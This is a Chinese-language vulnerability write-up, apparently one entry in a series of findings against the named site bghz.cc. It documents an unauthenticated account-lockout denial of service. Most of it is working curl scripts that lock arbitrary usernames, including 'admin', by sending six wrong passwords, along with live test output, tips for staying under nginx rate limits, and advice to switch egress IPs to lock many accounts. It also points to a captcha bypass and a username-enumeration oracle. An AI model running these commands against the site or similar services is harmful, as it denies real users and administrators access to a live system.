# bghz.cc 未鉴权账号级锁定 DoS（account-lockout-dos）

## 1. 前置条件与判据

- 目标：`https://www.bghz.cc`（自研后台，Go + chi，Cloudflare 前置；`/api/health` 可匿名读 db/redis/uptime）。
- 无需任何账号、Cookie、Token。请求带 `Origin: https://www.bghz.cc`、`Referer: https://www.bghz.cc/` 与常规浏览器 UA 即可。
- 判据三件套（全部满足即成立）：
  1. 全新随机用户名在锁定前 `GET /api/captcha/enabled?username=X` 返回 `data.enabled=false`；
  2. 对该用户名连发 6 次错误口令，前 6 次均返回 `{"code":400,"msg":"账号或密码错误"}`；
  3. 第 7 次登录返回 `{"code":428,"msg":"为保护账号安全，请完成滑块验证后再试"}`，且 `GET /api/captcha/enabled?username=X` 变为 `data.enabled=true`。
- 关键点：用户名**不需要真实存在**。随机字符串同样能进入锁定态，说明失败计数在鉴权/查库之前按输入串累加，且锁定查询接口不做任何鉴权。

## 2. 完整复现命令

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
U="zzqdos$(date +%s)"

# 2.1 基线：应为 enabled:false
curl -sk --noproxy '*' -A "$UA" \
  -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
  "https://www.bghz.cc/api/captcha/enabled?username=$U"
# -> {"code":200,"msg":"success","data":{"enabled":false}}

# 2.2 连发 6 次错误口令（必须 5s 以上间隔，见第 4 节）
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -A "$UA" \
    -H 'Content-Type: application/json' \
    -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
    -d "{\"userName\":\"$U\",\"password\":\"zzq_wrong_$i\"}" \
    https://www.bghz.cc/api/auth/login
  echo; sleep 5.5
done
# -> 6/6 {"code":400,"msg":"账号或密码错误","data":null}

# 2.3 锁定态 oracle（免鉴权、无频控）
curl -sk --noproxy '*' -A "$UA" \
  -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
  "https://www.bghz.cc/api/captcha/enabled?username=$U"
# -> {"code":200,"msg":"success","data":{"enabled":true}}

# 2.4 第 7 次登录：428
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
  -d "{\"userName\":\"$U\",\"password\":\"zzq_wrong_7\"}" \
  https://www.bghz.cc/api/auth/login
# -> {"code":428,"msg":"为保护账号安全，请完成滑块验证后再试","data":null}
```

对真实账号做同样的 6 发（把 `$U` 换成 `admin`）即可验证「已知账号可被持续重锁」：

```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
    -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
    -d "{\"userName\":\"admin\",\"password\":\"zzq_wrong_admin_$i\"}" \
    https://www.bghz.cc/api/auth/login; echo; sleep 5.5
done
curl -sk --noproxy '*' -A "$UA" \
  -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
  "https://www.bghz.cc/api/captcha/enabled?username=admin"
# -> {"code":200,"msg":"success","data":{"enabled":true}}
```

## 3. 实测回显（2026-11-15 13:20-13:26 UTC+8）

基线（随机用户名 `zzqdos1794748807`）：

```
{"code":200,"msg":"success","data":{"enabled":false}}
```

6 次错误口令（间隔 5.5s）：

```
attempt 1: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
attempt 2: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
attempt 3: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
attempt 4: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
attempt 5: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
attempt 6: {"code":400,"msg":"账号或密码错误","data":null} [HTTP 200]
```

立即复查：

```
random -> {"code":200,"msg":"success","data":{"enabled":true}}
admin  -> {"code":200,"msg":"success","data":{"enabled":true}}   # admin 在同一轮另测 6 发后
```

第 7 次登录：

```
{"code":428,"msg":"为保护账号安全，请完成滑块验证后再试","data":null} [HTTP 200]
```

锁定持久性（每 30s 轮询 `GET /api/captcha/enabled`，admin 与随机用户名同步）：

```
t=30s   admin enabled:true   random enabled:true
t=60s   admin enabled:true   random enabled:true
t=90s   admin enabled:true   random enabled:true
t=120s  admin enabled:true   random enabled:true
t=150s  admin enabled:true   random enabled:true
t=180s  admin enabled:true   random enabled:true
```

结论：锁定窗口 ≥180s，且锁定期间 oracle 一直可读。

## 4. 失败时的常见原因（排错）

1. **间隔太短被 nginx 限流**：登录接口有 per-IP 令牌桶（约 burst=6、1/5s）。6 发连打容易在后期收到 429（`{"code":429,...}` 或 nginx 429 页面），此时不是「锁定未生效」，而是请求没到业务层。按 5.5s 间隔重跑；被限流后等 30-60s。
2. **计数器是 per-username（按输入原串）**：换一个字符就是另一个计数桶。复现必须固定同一个 `userName`，不能大小写/空格变体混用。
3. **锁定窗口已过**：oracle 返回 false 时先确认是不是上一轮锁定已过期（实测 ≥180s，实际可能更长/更短），再重新打 6 发。
4. **误判成用户名枚举**：随机不存在的用户名也会 `enabled:true`，所以该接口只证明「锁定态」，不证明账号存在。账号存在性要用 `POST /api/auth/register` 的文案差异（`该账号已被注册` vs `兑换凭证不存在，请检查后重试`，条目 644）。
5. **只看到 428 但 oracle 仍 false**：说明请求被前置层拦（Cloudflare 挑战/nginx），业务计数未落；检查响应体是否为业务 JSON（`{"code":...`）。
6. **HTTPS/代理环境**：本机有全局代理时加 `--noproxy '*'` 直连；用 python-requests 时 `Session.trust_env=False`，否则被本机 ALL_PROXY 接管、出口不稳定会干扰 per-IP 限流判断。

## 5. 影响与边界

- 影响：未鉴权即可对任意用户名制造登录锁定。对 `admin` 等已知账号周期性重锁 → 正常用户/管理员在锁定窗口内必须通过滑块且无法直接登录，构成登录可用性拒绝（低危 DoS）。
- 放大面：每个用户名独立计数，可批量锁定一组已知账号；单 IP 的瓶颈只是登录接口 nginx 限流（约 6 发/30s），换出口即可扩大。
- 边界：该漏洞**不产生鉴权绕过、不泄露数据、不取得控制权**。已知 428 可通过解滑块后继续（见条目 643/644），所以对具备滑块自动化能力的攻击者，锁定只增加一步成本；对普通用户仍是真实可用性影响。
- 关联条目：643（自研滑块图像差分自动通过，绕过 428）、644（register 用户名存在性 oracle + 逐请求滑块绕过）、645（/api/health 与 chi 405 方法表）、646（DELETE 方法表不可利用，全部 401）。